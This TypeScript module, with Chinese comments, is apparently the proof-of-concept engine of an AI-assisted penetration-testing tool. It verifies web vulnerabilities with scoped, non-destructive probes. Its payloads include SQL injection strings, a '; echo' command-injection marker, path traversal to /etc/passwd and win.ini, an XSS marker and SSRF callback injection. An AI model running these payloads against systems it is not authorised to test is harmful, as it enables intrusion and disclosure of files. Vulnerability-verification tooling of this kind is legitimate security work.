import dns from 'node:dns'
import { promisify } from 'node:util'
import type { PentestScope } from '../shared/types'
import { classifyAction } from '../shared/action-policy'
import { checkScopeResolved, extractHost, isIpLiteral, isPrivateIp } from './scope-guard'
import { rawRequest, type RawResponse, type PentestToolContext } from './pentest-tools'
import { getCveEntry, POC_CATALOG } from './intel'
import { writePocArtifact } from './action-log'
import { DEFAULT_PENTEST_POLICY, type PentestPolicy } from '../shared/pentest-policy'

/**
 * 0.8.0 非破坏性 PoC 验证引擎：
 * - 只做漏洞真实性验证，不含病毒木马、WebShell、破坏数据、DoS、横向移动、凭据外带。
 * - 目标边界与私网回显限制由 PentestPolicy 配置（默认关闭，便于本地靶标与自建回显）。
 * - 输出 verdict + 原始请求/响应摘要，供发现库做证据门禁与溯源。
 */

export type PocVerdict = 'indicated' | 'not_indicated' | 'inconclusive'

export interface PocResult {
  pocId: string
  verdict: PocVerdict
  summary: string
  request: string
  response: string
  blocked?: string
}

const resolve4 = promisify(dns.resolve4)
const resolve6 = promisify(dns.resolve6)

function marker(): string {
  return 'AIME_POC_' + Math.random().toString(36).slice(2, 10)
}

function encode(value: string): string {
  return encodeURIComponent(value)
}

/** 将 PoC 值注入 URL 查询参数或 {poc} 占位符 */
export function injectValue(url: string, param: string, value: string): string {
  const raw = String(url || '')
  if (raw.includes('{poc}')) return raw.replace(/\{poc\}/g, value)
  if (!param) return raw
  const u = new URL(raw)
  const key = String(param)
  if (u.searchParams.has(key)) {
    u.searchParams.set(key, value)
  } else {
    u.searchParams.append(key, value)
  }
  return u.toString()
}

async function validateCallback(callbackUrl: string, policy: PentestPolicy): Promise<string | null> {
  let parsed: URL
  try {
    parsed = new URL(callbackUrl)
  } catch {
    return '回显地址格式错误'
  }
  if (parsed.protocol !== 'http:' && parsed.protocol !== 'https:') return '回显地址仅支持 http/https'
  const host = extractHost(callbackUrl)
  const ips: string[] = isIpLiteral(host) ? [host] : []
  if (!ips.length) {
    try { ips.push(...(await resolve4(host))) } catch { /* ignore */ }
    try { ips.push(...(await resolve6(host))) } catch { /* ignore */ }
  }
  if (ips.length === 0) return '回显地址无法解析'
  if (!policy.allowPrivateCallback && ips.some((ip) => isPrivateIp(ip))) {
    return '回显地址解析到私网/回环地址，已拒绝（可在设置中开启私网回显）'
  }
  return null
}

function describe(res: RawResponse): string {
  const head = Object.entries(res.headers)
    .map(([k, v]) => `${k}: ${Array.isArray(v) ? v.join(', ') : v}`)
    .join('\n')
  return `HTTP ${res.status}\n${head}\n\n${res.body.slice(0, 3000)}`
}

async function req(url: string, extraHeaders: Record<string, string> = {}, method = 'GET', body?: string): Promise<{ request: string; res: RawResponse }> {
  const headers = { 'User-Agent': 'Aime-PoC/0.7 (non-destructive)', ...extraHeaders }
  const res = await rawRequest(url, method, headers, body)
  const headerLines = Object.entries(headers).map(([k, v]) => `${k}: ${v}`).join('\n')
  return {
    request: `${method} ${url}\n${headerLines}${body ? `\n\n${body.slice(0, 600)}` : ''}`,
    res
  }
}

export async function runPoc(
  pocId: string,
  args: Record<string, any>,
  ctx: PentestToolContext & { dataDir?: string }
): Promise<PocResult> {
  const id = String(pocId || '').trim()
  const template = POC_CATALOG.find((p) => p.id === id)
  if (!template) {
    return { pocId: id, verdict: 'inconclusive', summary: `未知 PoC 模板：${id}`, request: '', response: '' }
  }

  // 红线二次检查：即便模型传了恶意参数也不执行
  const decision = classifyAction(JSON.stringify(args))
  if (!decision.allowed) {
    return { pocId: id, verdict: 'inconclusive', summary: decision.reason, request: '', response: '', blocked: decision.reason }
  }

  const policy = ctx.policy || DEFAULT_PENTEST_POLICY
  const url = String(args.url ?? '').trim()
  if (!url) return { pocId: id, verdict: 'inconclusive', summary: '缺少 url 参数', request: '', response: '' }
  const scopeErr = await checkScopeResolved(ctx.scope, url, policy)
  if (!scopeErr.allowed) {
    const msg = `【目标边界拦截】${scopeErr.reason}。PoC 未执行。`
    return { pocId: id, verdict: 'inconclusive', summary: msg, request: '', response: '', blocked: msg }
  }
  const param = String(args.param ?? '').trim()
  const tag = marker()

  try {
    switch (id) {
      case 'sqli_boolean': {
        const base = await req(injectValue(url, param, String(args.baseline ?? '1')))
        const t = await req(injectValue(url, param, "1' AND '1'='1"))
        const f = await req(injectValue(url, param, "1' AND '1'='2"))
        const diff = t.res.body.length !== f.res.body.length || t.res.status !== f.res.status ||
          (t.res.body !== f.res.body && f.res.body.length < t.res.body.length * 0.9)
        const verdict: PocVerdict = diff ? 'indicated' : 'not_indicated'
        return {
          pocId: id, verdict,
          summary: diff
            ? '布尔条件真/假响应存在明显差异，存在 SQL 注入指示；建议人工核对参数上下文与过滤逻辑。'
            : '布尔真/假响应未观察到稳定差异，未发现 SQL 注入指示（不排除盲注或参数不在此处）。',
          request: [base.request, t.request, f.request].join('\n\n---\n\n'),
          response: [`基线 HTTP ${base.res.status} len=${base.res.body.length}`, `真 HTTP ${t.res.status} len=${t.res.body.length}`, `假 HTTP ${f.res.status} len=${f.res.body.length}`, describe(f.res)].join('\n\n')
        }
      }
      case 'sqli_time': {
        const b0 = Date.now()
        const base = await req(injectValue(url, param, '1'))
        const bTime = Date.now() - b0
        const t0 = Date.now()
        const slow = await req(injectValue(url, param, encode("1' AND (SELECT SLEEP(2))-- ")))
        const sTime = Date.now() - t0
        const verdict: PocVerdict = sTime - bTime >= 1400 ? 'indicated' : 'not_indicated'
        return {
          pocId: id, verdict,
          summary: `基线 ${bTime}ms，短延时探测 ${sTime}ms（差值 ${sTime - bTime}ms）。${verdict === 'indicated' ? '观察到稳定延时，存在时间盲注指示。' : '未观察到明显延时。'}`,
          request: [base.request, slow.request].join('\n\n---\n\n'),
          response: [`基线 ${bTime}ms / HTTP ${base.res.status}`, `延时探测 ${sTime}ms / HTTP ${slow.res.status}`, describe(slow.res)].join('\n')
        }
      }
      case 'sqli_union_meta': {
        const payload = encode("1' UNION SELECT NULL,version(),NULL-- ")
        const { request, res } = await req(injectValue(url, param, payload))
        const features = /(mysql|mariadb|postgresql|mssql|sqlite|oracle)\s*[\d.]|^\s*[\d]+\.[\d]+\.[\d]+/im.exec(res.body)
        return {
          pocId: id,
          verdict: features ? 'indicated' : 'inconclusive',
          summary: features
            ? `UNION 只读元信息请求返回疑似数据库版本特征：${features[0]}`
            : '未在响应中看到数据库元信息回显；需确认列数与输出位后再判断。',
          request, response: describe(res)
        }
      }
      case 'xss_marker': {
        const payload = `<aime-poc-${tag.slice(-8)}>`
        const { request, res } = await req(injectValue(url, param, encode(payload)))
        const reflected = res.body.includes(payload) || res.body.includes(tag.slice(-8))
        const rawJsonEscaped = res.body.includes('\\u003c')
        return {
          pocId: id,
          verdict: reflected && !rawJsonEscaped ? 'indicated' : reflected ? 'inconclusive' : 'not_indicated',
          summary: reflected
            ? rawJsonEscaped
              ? '标记被 JSON 转义回显，可能是安全的文本输出，需人工核对上下文。'
              : '无害 marker 未转义回显，存在 XSS 指示（未使用外带或会话劫持载荷）。'
            : '未在响应中观察到 marker 回显。',
          request, response: describe(res)
        }
      }
      case 'ssrf_echo': {
        const callback = String(args.callbackUrl ?? '').trim()
        if (!callback) {
          return { pocId: id, verdict: 'inconclusive', summary: 'SSRF 验证需提供 callbackUrl（你自建的公网回显地址或 DNSLog 域名）。', request: '', response: '' }
        }
        const err = await validateCallback(callback, policy)
        if (err) return { pocId: id, verdict: 'inconclusive', summary: err, request: '', response: '', blocked: err }
        const { request, res } = await req(injectValue(url, param, encode(callback)))
        return {
          pocId: id, verdict: 'inconclusive',
          summary: `已向参数注入授权回显地址 ${callback}（HTTP ${res.status}）。是否触发出站请求请查看回显平台日志；本工具不伪造回显结果。`,
          request, response: describe(res)
        }
      }
      case 'cmdi_marker': {
        const payload = `; echo ${tag}`
        const { request, res } = await req(injectValue(url, param, encode(payload)))
        const hit = res.body.includes(tag)
        return {
          pocId: id, verdict: hit ? 'indicated' : 'not_indicated',
          summary: hit ? '响应中出现无害 echo 标记，存在命令注入指示（未执行任何破坏性命令）。' : '未观察到 echo 标记回显。',
          request, response: describe(res)
        }
      }
      case 'lfi_read': {
        const allow = new Set(['/etc/passwd', 'win.ini', '/etc/hosts', 'boot.ini'])
        const file = String(args.file ?? '/etc/passwd')
        if (!allow.has(file)) {
          return { pocId: id, verdict: 'inconclusive', summary: '只允许只读系统文件 /etc/passwd、/etc/hosts、win.ini、boot.ini。', request: '', response: '' }
        }
        const payload = file === 'win.ini' ? '..\\..\\..\\..\\..\\..\\win.ini' : '../../../../../../etc/passwd'
        const { request, res } = await req(injectValue(url, param, encode(payload)))
        const hit = /root:.*:0:0:|\[boot\]|\[windows\]/i.test(res.body)
        return {
          pocId: id, verdict: hit ? 'indicated' : 'not_indicated',
          summary: hit ? '响应包含系统只读文件内容特征，存在路径穿越指示。' : '未在响应中看到系统文件特征。',
          request, response: describe(res)
        }
      }
      case 'authz_read': {
        const { request, res } = await req(url, { Cookie: '' })
        const unauthorizedOk = res.status >= 200 && res.status < 300 && res.body.length > 50
        return {
          pocId: id, verdict: unauthorizedOk ? 'indicated' : 'not_indicated',
          summary: unauthorizedOk
            ? `未携带认证信息访问返回 HTTP ${res.status} 且有正文，存在未授权访问指示；请核对端点是否本应公开。`
            : `未携带认证信息返回 HTTP ${res.status}，未见明显未授权访问。`,
          request, response: describe(res)
        }
      }
      case 'cve_probe': {
        const cve = String(args.cve ?? '').trim().toUpperCase()
        const entry = getCveEntry(cve)
        if (!entry) {
          return { pocId: id, verdict: 'inconclusive', summary: `本地轻量 CVE 索引中无 ${cve}；请在设置中导入对应数据集或以 NVD/OSV 在线情报为准。`, request: '', response: '' }
        }
        const probePath = String(args.probePath ?? entry.probePath ?? '/')
        const target = new URL(probePath, url).toString()
        const chk = await checkScopeResolved(ctx.scope, target, policy)
        if (!chk.allowed) return { pocId: id, verdict: 'inconclusive', summary: `【目标边界拦截】${chk.reason}`, request: '', response: '', blocked: chk.reason }
        const { request, res } = await req(target)
        const featureHit = entry.probeFeature ? new RegExp(entry.probeFeature, 'i').test(res.body + ' ' + JSON.stringify(res.headers)) : false
        return {
          pocId: id,
          verdict: featureHit ? 'indicated' : 'inconclusive',
          summary: `${entry.cve}（${entry.summary}）非破坏性检测：HTTP ${res.status}，${
            featureHit ? '命中响应特征' : '未命中特征'
          }。官方修复版本：${entry.fixedVersion}。建议结合版本指纹判定适用性，勿仅凭单次特征定性。${entry.nonDestructiveCheck ? ' 推荐验证：' + entry.nonDestructiveCheck : ''}`,
          request, response: describe(res)
        }
      }
      case 'upload_probe': {
        const boundary = '----AimePocBoundary' + tag.slice(-6)
        const content = `Aime non-destructive upload probe ${tag}\nNo executable content.\n`
        const filePart = [
          `--${boundary}`,
          'Content-Disposition: form-data; name="file"; filename="aime_poc_probe.txt"',
          'Content-Type: text/plain',
          '',
          content.trim(),
          `--${boundary}--`
        ].join('\r\n')
        let artifact = ''
        if (ctx.dataDir) artifact = writePocArtifact(ctx.dataDir, 'upload-probe', content)
        const { request, res } = await req(url, { 'Content-Type': `multipart/form-data; boundary=${boundary}` }, 'POST', filePart)
        const hit = res.status < 400 && (res.body.includes(tag) || /upload|success|ok/i.test(res.body))
        return {
          pocId: id, verdict: hit ? 'indicated' : 'inconclusive',
          summary: `${hit ? '目标接受无害文本探针' : '未见明确接受迹象'}（HTTP ${res.status}）。探针内容仅为纯文本标记，不含脚本；本地留痕：${artifact || '未设置'}。目标侧残留文件需人工清理。`,
          request, response: describe(res)
        }
      }
      default:
        return { pocId: id, verdict: 'inconclusive', summary: `模板 ${id} 暂未实现`, request: '', response: '' }
    }
  } catch (error) {
    return {
      pocId: id, verdict: 'inconclusive',
      summary: `PoC 执行失败：${(error as Error).message}（如实记录失败，不得推断漏洞）`,
      request: '', response: ''
    }
  }
}

export function formatPocResult(result: PocResult): string {
  const verdictLabel = {
    indicated: '存在指示（需结合上下文确认）',
    not_indicated: '未见指示',
    inconclusive: '无法判定'
  }[result.verdict]
  const lines = [
    `PoC：${result.pocId}｜判定：${verdictLabel}`,
    `结论：${result.summary}`,
    '',
    '【请求】',
    result.request || '（无）',
    '',
    '【响应】',
    result.response || '（无）',
    '',
    '说明：非破坏性 PoC 仅提供验证线索；写入 confirmed 发现时必须绑定本次 [toolCallId] 与上述原始请求/响应。'
  ]
  return lines.join('\n')
}
